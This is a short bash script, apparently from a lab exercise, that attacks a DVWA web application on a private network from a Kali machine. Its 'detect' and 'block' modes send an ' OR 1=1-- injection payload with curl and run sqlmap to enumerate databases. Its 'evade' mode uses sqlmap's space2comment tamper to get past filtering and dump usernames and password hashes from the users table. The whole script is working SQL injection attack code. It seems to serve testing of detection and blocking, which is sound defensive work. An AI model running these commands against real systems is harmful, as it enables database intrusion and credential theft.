#!/usr/bin/env bash
# KB2 SQLi Demo Script (Run from Kali 192.168.60.20)
# Usage: ./attacks/kb2_sqli.sh <PHPSESSID> [detect|block|evade]

set -euo pipefail
SESSID="${1:?Usage: $0 <PHPSESSID> [detect|block|evade]}"
MODE="${2:-detect}"
TARGET="http://192.168.60.10/vulnerabilities/sqli/?id=1&Submit=Submit"
COOKIE="PHPSESSID=${SESSID}; security=low"

case "$MODE" in
  detect|block)
    echo "[*] Running manual SQLi payloads ($MODE)..."
    curl -s -m 5 -b "$COOKIE" "http://192.168.60.10/vulnerabilities/sqli/?id=%27+OR+1%3D1--&Submit=Submit" | grep -i "First name" || echo "[!] Manual payload blocked or no output"
    echo "[*] Running sqlmap ($MODE)..."
    sqlmap -u "$TARGET" --cookie="$COOKIE" --batch --flush-session --dbs
    ;;
  evade)
    echo "[*] Running sqlmap with --tamper=space2comment (evasion)..."
    sqlmap -u "$TARGET" --cookie="$COOKIE" --tamper=space2comment --batch --flush-session -D dvwa -T users -C user,password --dump
    ;;
  *)
    echo "Invalid mode: $MODE (use detect, block, or evade)"
    exit 1
    ;;
esac
